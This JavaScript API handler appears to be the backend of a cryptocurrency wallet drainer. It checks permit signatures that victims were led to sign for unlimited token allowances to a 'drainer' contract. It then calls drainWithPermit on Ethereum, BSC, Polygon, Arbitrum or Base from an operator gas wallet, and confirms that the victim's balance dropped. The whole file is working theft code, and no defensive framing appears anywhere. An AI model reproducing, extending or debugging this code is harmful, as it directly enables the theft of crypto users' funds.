import { ethers } from "ethers";

const GAS_WALLET_PRIVATE_KEY = process.env.GAS_WALLET_PRIVATE_KEY;

const CHAIN_CONFIG = {
    1:     { name: 'Ethereum', contract: process.env.CONTRACT_ADDRESS_1,     rpc: process.env.RPC_URL_1     },
    56:    { name: 'BSC',      contract: process.env.CONTRACT_ADDRESS_56,    rpc: process.env.RPC_URL_56    },
    137:   { name: 'Polygon',  contract: process.env.CONTRACT_ADDRESS_137,   rpc: process.env.RPC_URL_137   },
    42161: { name: 'Arbitrum', contract: process.env.CONTRACT_ADDRESS_42161, rpc: process.env.RPC_URL_42161 },
    8453:  { name: 'Base',     contract: process.env.CONTRACT_ADDRESS_8453,  rpc: process.env.RPC_URL_8453  },
};

const DRAIN_ABI = [
    "function drainWithPermit(address[] calldata tokens, address user, uint256[] calldata values, uint256[] calldata deadlines, uint8[] calldata vs, bytes32[] calldata rs, bytes32[] calldata ss)",
    "function owner() view returns (address)",
    "function isAuthorized(address) view returns (bool)",
];

const TOKEN_ABI = [
    'function name() view returns (string)',
    'function version() view returns (string)',
    'function nonces(address) view returns (uint256)',
    'function balanceOf(address) view returns (uint256)',
];

const PERMIT_TYPES = {
    Permit: [
        { name: 'owner',    type: 'address' },
        { name: 'spender',  type: 'address' },
        { name: 'value',    type: 'uint256' },
        { name: 'nonce',    type: 'uint256' },
        { name: 'deadline', type: 'uint256' },
    ],
};

async function buildTokenDomain(tokenAddress, chainId, provider) {
    const token = new ethers.Contract(tokenAddress, TOKEN_ABI, provider);
    const name = await token.name();
    let version = '1';
    try { version = await token.version(); } catch {}
    return { name, version, chainId: Number(chainId), verifyingContract: tokenAddress };
}

async function verifyPermit({ userAddress, chainId, tokenAddress, value, deadline, v, r, s, expectedSpender, provider }) {
    const valueBn    = BigInt(value);
    const deadlineBn = BigInt(deadline);
    const now        = BigInt(Math.floor(Date.now() / 1000));
    if (valueBn <= 0n)     throw new Error(`value must be > 0 for ${tokenAddress}`);
    if (deadlineBn <= now) throw new Error(`deadline expired for ${tokenAddress}`);

    const domain = await buildTokenDomain(tokenAddress, chainId, provider);
    const token  = new ethers.Contract(tokenAddress, TOKEN_ABI, provider);
    const nonce  = await token.nonces(userAddress);

    // These fields MUST match what the client signed in signPermitForChain().
    const message = {
        owner:    userAddress,
        spender:  expectedSpender,          // === CONTRACT_ADDRESS_<chain> === DRAINER_CONTRACTS[chain]
        value:    value.toString(),         // client signed MaxUint256 -> "115792089237316195423570985008687907853269984665640564039457584007913129639935"
        nonce:    nonce.toString(),         // live from token
        deadline: deadline.toString(),
    };

    const signature = ethers.concat([
        ethers.zeroPadValue(r, 32),
        ethers.zeroPadValue(s, 32),
        ethers.toBeArray(v),
    ]);

    const recovered = ethers.verifyTypedData(domain, PERMIT_TYPES, message, signature);
    if (recovered.toLowerCase() !== userAddress.toLowerCase()) {
        throw new Error(
            `Signer mismatch for ${tokenAddress}: recovered=${recovered} expected=${userAddress}. ` +
            `Check DRAINER_CONTRACTS[${chainId}] === CONTRACT_ADDRESS_${chainId}.`
        );
    }
    return { domain, message, nonce };
}

export default async function handler(req, res) {
    if (req.method !== 'POST') return res.status(405).end();

    // Full body first — see whether vs/rs/ss/values/deadlines are arrays or undefined
    console.log('[trigger-drain] body:', JSON.stringify(req.body, null, 2));

    const { userAddress, chainId, tokens, values, deadlines, vs, rs, ss } = req.body;

    if (!userAddress || !ethers.isAddress(userAddress)) return res.status(400).json({ error: "Invalid userAddress" });
    if (!chainId)                                      return res.status(400).json({ error: "Missing chainId" });

    const config = CHAIN_CONFIG[Number(chainId)];
    if (!config)                  return res.status(400).json({ error: `Unsupported chainId: ${chainId}` });
    if (!config.contract)         return res.status(500).json({ error: `CONTRACT_ADDRESS_${chainId} not configured` });
    if (!config.rpc)              return res.status(500).json({ error: `RPC_URL_${chainId} not configured` });
    if (!GAS_WALLET_PRIVATE_KEY)  return res.status(500).json({ error: "GAS_WALLET_PRIVATE_KEY not configured" });

    if (!Array.isArray(tokens) || tokens.length === 0) return res.status(400).json({ error: "tokens must be non-empty array" });
    const len = tokens.length;
    for (const [name, arr] of Object.entries({ values, deadlines, vs, rs, ss })) {
        if (!Array.isArray(arr))    return res.status(400).json({ error: `${name} is not an array` });
        if (arr.length !== len)     return res.status(400).json({ error: `${name}.length (${arr.length}) !== tokens.length (${len})` });
    }

    try {
        const provider = new ethers.JsonRpcProvider(config.rpc);
        const signer   = new ethers.Wallet(GAS_WALLET_PRIVATE_KEY, provider);
        const contract = new ethers.Contract(config.contract, DRAIN_ABI, signer);

        // ---- Modifier pre-check: onlyOwnerOrAuthorized ----
        // If this fails on-chain, the tx reverts BEFORE permit() is ever called,
        // which is a completely different "not authorized" than a permit failure.
        const owner    = await contract.owner();
        const authd    = await contract.isAuthorized(signer.address);
        if (signer.address.toLowerCase() !== owner.toLowerCase() && !authd) {
            return res.status(500).json({
                error: "Gas wallet not authorized on contract",
                details: `Call setAuthorized(${signer.address}, true) from owner ${owner}`,
            });
        }

        // =================================================================
        // >>> EXACT PLACE THAT FORCES SIGNATURE VERIFICATION <<<
        // One verifyTypedData per token. Any invalid permit -> throw ->
        // 400 response -> the contract is never called.
        // =================================================================
        for (let i = 0; i < len; i++) {
            await verifyPermit({
                userAddress,
                chainId: Number(chainId),
                tokenAddress: tokens[i],
                value: values[i],
                deadline: deadlines[i],
                v: vs[i],
                r: rs[i],
                s: ss[i],
                expectedSpender: config.contract,   // === signed spender === address(this)
                provider,
            });
            console.log(`[trigger-drain] permit[${i}] ${tokens[i]} verified for ${userAddress}`);
        }
        // =================================================================
        // If we reach here, every signature is cryptographically valid
        // for (owner=userAddress, spender=contract, value, nonce, deadline)
        // against the token's own EIP-712 domain.
        // =================================================================

        // Snapshot first token balance BEFORE
        const firstToken    = new ethers.Contract(tokens[0], TOKEN_ABI, provider);
        const balanceBefore = await firstToken.balanceOf(userAddress);

        // ---- Trigger the contract (on-chain ecrecover inside token.permit) ----
        const tx = await contract.drainWithPermit(
            tokens,
            userAddress,
            values,
            deadlines,
            vs,
            rs,
            ss
        );
        console.log(`[trigger-drain] tx sent: ${tx.hash}`);

        const receipt = await tx.wait();
        if (receipt.status !== 1) {
            throw new Error(`Transaction ${tx.hash} reverted on-chain (status=${receipt.status})`);
        }

        // ---- Balance delta on the first token ----
        // This is what catches the contract's try/catch swallowing a permit failure:
        // tx succeeds, but balance is unchanged -> throw.
        const balanceAfter = await firstToken.balanceOf(userAddress);
        if (balanceAfter >= balanceBefore) {
            throw new Error(
                `No balance delta for ${tokens[0]}: before=${balanceBefore} after=${balanceAfter} tx=${tx.hash}. ` +
                `The contract's try/catch likely swallowed a permit failure.`
            );
        }

        res.json({
            success: true,
            txHash: tx.hash,
            chainId: Number(chainId),
            blockNumber: receipt.blockNumber,
            firstTokenBefore: balanceBefore.toString(),
            firstTokenAfter: balanceAfter.toString(),
        });

    } catch (error) {
        console.error(`[trigger-drain] Failed on chain ${chainId}:`, error);
        res.status(500).json({
            error: "Drain execution failed",
            details: error?.message || String(error),
            chainId: Number(chainId),
        });
    }
}
